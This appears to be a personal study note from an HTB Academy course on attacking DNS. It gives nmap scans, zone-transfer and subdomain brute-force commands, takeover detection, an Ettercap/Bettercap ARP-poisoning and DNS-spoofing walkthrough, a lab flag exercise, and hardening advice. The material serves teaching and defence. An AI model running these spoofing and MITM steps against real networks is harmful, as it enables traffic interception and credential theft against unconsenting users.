---
tags:
  - cpts
  - dns
  - zone-transfer
  - subdomain-takeover
  - spoofing
  - network-attacks
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🔓 DNS (Domain Name System) Attacks

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against DNS services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. DNS attacks can lead to **information disclosure, domain takeover, traffic redirection, and man-in-the-middle attacks**.
> 
> > *"The Domain Name System (DNS) translates domain names (e.g., hackthebox.com) to the numerical IP addresses (e.g., 104.17.42.72). Since nearly all network applications use DNS, attacks against DNS servers represent one of the most prevalent and significant threats today."*

---

## 🏗️ DNS Attack Methodology

> [!INFO] Attack Chain & Objectives
> **Attack Chain Overview:**
> ```text
> Service Discovery → Zone Transfer Exploitation → Subdomain Enumeration → Domain Takeover → DNS Spoofing
> ```
> 
> **Key Attack Objectives:**
> - **DNS zone transfers** for internal network mapping and information gathering.
> - **Subdomain enumeration** to expand the attack surface.
> - **Domain/subdomain takeover** for content control and phishing.
> - **DNS cache poisoning** for traffic redirection.
> - **DNS spoofing** for local man-in-the-middle (MITM) attacks.

---

## 📍 Service Discovery & Enumeration

> [!EXAMPLE] DNS Port Detection & Scanning
> ```bash
> # Default DNS ports: UDP/53, TCP/53
> nmap -p53 -Pn -sV -sC 10.10.110.213
> 
> # Full DNS service enumeration (UDP & TCP scripts)
> nmap -p53 -sU -sV --script dns-* 10.10.110.213
> 
> # DNS version detection (NSID)
> nmap -p53 --script dns-nsid 10.10.110.213
> 
> # DNS recursion check (Open Resolver detection)
> nmap -p53 --script dns-recursion 10.10.110.213
> ```

> [!CHECK] Key Information to Extract
> - **DNS server software:** BIND, Microsoft DNS, Unbound, etc.
> - **Version information:** For vulnerability research (e.g., CVE mapping).
> - **Zone information:** SOA records, serial numbers, primary nameservers.
> - **Recursion capabilities:** Open resolvers can be abused for DNS amplification DDoS attacks.
> - **DNS security features:** DNSSEC validation status.

---

## 🗄️ DNS Zone Transfer Attacks (AXFR)

> [!INFO] Understanding Zone Transfers
> - **Definition:** A mechanism to copy the DNS database from a primary server to a secondary server.
> - **Default behavior:** Often misconfigured to allow unauthenticated requests from any IP.
> - **Risk:** Complete DNS namespace disclosure (internal IPs, subdomains, TXT records containing secrets).
> - **Protocol:** Uses **TCP/53** for reliable transmission (unlike standard queries which use UDP/53).

> [!EXAMPLE] Using DIG for AXFR
> ```bash
> # Attempt zone transfer
> dig AXFR @ns1.inlanefreight.htb inlanefreight.htb
> ```
> 
> **Expected successful output:**
> ```text
> inlanefrieght.htb.         604800  IN      SOA     localhost. root.localhost. 2 604800 86400 2419200 604800
> inlanefrieght.htb.         604800  IN      NS      localhost.
> admin.inlanefrieght.htb.   604800  IN      A       10.129.110.21
> hr.inlanefrieght.htb.      604800  IN      A       10.129.110.25
> support.inlanefrieght.htb. 604800  IN      A       10.129.110.28
> ;; XFR size: 8 records (messages 1, bytes 289)
> ```

> [!EXAMPLE] Alternative Zone Transfer Methods
> ```bash
> # Using nslookup (Interactive)
> nslookup
> > server ns1.inlanefreight.htb
> > set type=any
> > ls -d inlanefreight.htb
> 
> # Using host command
> host -t axfr inlanefreight.htb ns1.inlanefreight.htb
> 
> # Using dnsrecon
> dnsrecon -d inlanefreight.htb -t axfr
> 
> # Using fierce for comprehensive analysis
> fierce --domain zonetransfer.me
> ```

---

## 🔍 Subdomain Enumeration & Domain Takeover

> [!EXAMPLE] Subdomain Discovery Techniques
> ```bash
> # Subdomain enumeration with Subfinder (Passive OSINT)
> subfinder -d inlanefreight.com -v
> 
> # Subbrute for Internal Networks (Active Brute-force)
> git clone https://github.com/TheRook/subbrute.git && cd subbrute
> echo "ns1.inlanefreight.com" > ./resolvers.txt
> ./subbrute inlanefreight.com -s ./names.txt -r ./resolvers.txt
> 
> # Gobuster DNS brute-forcing
> gobuster dns -d inlanefreight.htb -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt
> ```

> [!ATTENTION] Domain Takeover Attacks (Subdomain Takeover)
> **Concept:** 
> A CNAME record points `sub.target.com` → `anotherdomain.com`. If `anotherdomain.com` expires or the underlying service is deleted (e.g., an unclaimed AWS S3 bucket, GitHub Pages, Heroku app), an attacker can register the service, effectively taking over `sub.target.com` and serving malicious content or stealing cookies.
> 
> **Detection Example:**
> ```bash
> host support.inlanefreight.com
> # support.inlanefreight.com is an alias for inlanefreight.s3.amazonaws.com
> 
> curl https://support.inlanefreight.com
> # <Error><Code>NoSuchBucket</Code><Message>The specified bucket does not exist</Message></Error>
> ```
> *Reference: [can-i-take-over-xyz](https://github.com/EdOverflow/can-i-take-over-xyz) for vulnerable service fingerprints.*

---

## 🕷️ DNS Spoofing & Cache Poisoning

> [!INFO] Understanding DNS Cache Poisoning
> **Goal:** Alter legitimate DNS records with false information to redirect traffic to attacker-controlled servers.
> **Methods:**
> 1. **MITM attacks:** ARP spoofing + intercepting DNS traffic on local networks.
> 2. **Server vulnerabilities:** Exploiting flaws like the Kaminsky attack (predictable transaction IDs).
> 3. **Local compromise:** Modifying `/etc/hosts` or local router DNS settings.

> [!EXAMPLE] Ettercap DNS Spoofing (MITM)
> **Step 1: Configure DNS Spoofing**
> ```bash
> # Edit Ettercap DNS configuration
> sudo nano /etc/ettercap/etter.dns
> 
> # Add spoofing entries
> inlanefreight.com      A   192.168.225.110
> *.inlanefreight.com    A   192.168.225.110
> ```
> 
> **Step 2: Execute MITM Attack**
> ```bash
> # Launch Ettercap GUI
> sudo ettercap -G
> # 1. Hosts > Scan for Hosts
> # 2. Add target IP to Target1, Gateway IP to Target2
> # 3. MITM > ARP Poisoning
> # 4. Plugins > Manage Plugins > dns_spoof (Enable)
> ```

> [!EXAMPLE] Alternative: Bettercap (Modern MITM)
> ```bash
> sudo bettercap -iface eth0
> 
> # Bettercap commands
> > set dns.spoof.domains inlanefreight.com
> > set dns.spoof.address 192.168.225.110
> > dns.spoof on
> > arp.spoof on
> ```

---

## 🎯 HTB Academy Lab Scenarios

> [!SUCCESS] Lab Scenario: DNS Zone Transfer Exploitation
> **Task:** Find all DNS records for "inlanefreight.htb" domain and submit the flag found as a DNS record.
> 
> **Step 1: Setup Subbrute & Resolvers**
> ```bash
> git clone https://github.com/TheRook/subbrute.git && cd subbrute/
> echo "10.129.137.154" > resolvers.txt # Target DNS IP
> ```
> 
> **Step 2: Subdomain Enumeration**
> ```bash
> python3 subbrute.py inlanefreight.htb -s /opt/useful/SecLists/Discovery/DNS/namelist.txt -r resolvers.txt
> # Output: helpdesk.inlanefreight.htb, hr.inlanefreight.htb, ns.inlanefreight.htb
> ```
> 
> **Step 3: Zone Transfer on Discovered Subdomains**
> ```bash
> # Perform zone transfer on 'hr' subdomain and search for TXT records
> dig axfr hr.inlanefreight.htb @10.129.137.154 | grep "TXT"
> ```
> 
> **Flag Extraction:**
> ```text
> hr.inlanefreight.htb.	604800	IN	TXT	"HTB{...}"
> ```

---

## 📋 DNS Attack Checklist & Defense

> [!TODO] DNS Attack Checklist
> **Discovery & Enumeration:**
> - [ ] Port scanning (UDP/53 and TCP/53).
> - [ ] Version enumeration & Recursion testing.
> - [ ] Zone transfer testing (AXFR queries on main domain and subdomains).
> 
> **Information Gathering:**
> - [ ] Subdomain enumeration (Subfinder, Subbrute, Gobuster).
> - [ ] DNS record analysis (A, CNAME, MX, TXT).
> 
> **Exploitation:**
> - [ ] Zone transfer exploitation.
> - [ ] Subdomain takeover (CNAME dangling records).
> - [ ] DNS cache poisoning / Spoofing (MITM).

> [!CHECK] Defense & Mitigation Strategies
> **DNS Server Hardening:**
> - **Disable zone transfers:** Restrict AXFR to authorized secondary servers only via ACLs (`allow-transfer { trusted_ips; };`).
> - **Enable DNSSEC:** Cryptographic DNS response validation to prevent spoofing.
> - **Implement access controls:** IP-based query restrictions (allow recursion only for internal clients).
> - **Rate limiting:** Prevent DNS amplification attacks.
> 
> **Network Security & Monitoring:**
> - **Encrypted DNS:** Enforce DNS over HTTPS (DoH) or DNS over TLS (DoT) to prevent local MITM.
> - **Split DNS:** Separate internal and external DNS namespaces to hide internal topology.
> - **Monitoring:** Log and alert on AXFR queries, unusual query volumes, and dangling CNAME records.

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> - **Zone Transfers (AXFR):** Always test TCP/53 for misconfigured zone transfers; they frequently leak internal IP schemes, hostnames, and sensitive TXT records.
> - **Subdomain Takeover:** Dangling CNAME records pointing to unclaimed cloud services (AWS S3, GitHub Pages) are high-severity web/DNS vulnerabilities that can lead to session hijacking.
> - **Spoofing:** On local networks, ARP poisoning combined with DNS spoofing (Ettercap/Bettercap) is highly effective for credential harvesting via fake login portals.
> - **Defense:** Restrict AXFR, enable DNSSEC, enforce DoH/DoT, and regularly audit DNS records for dangling pointers.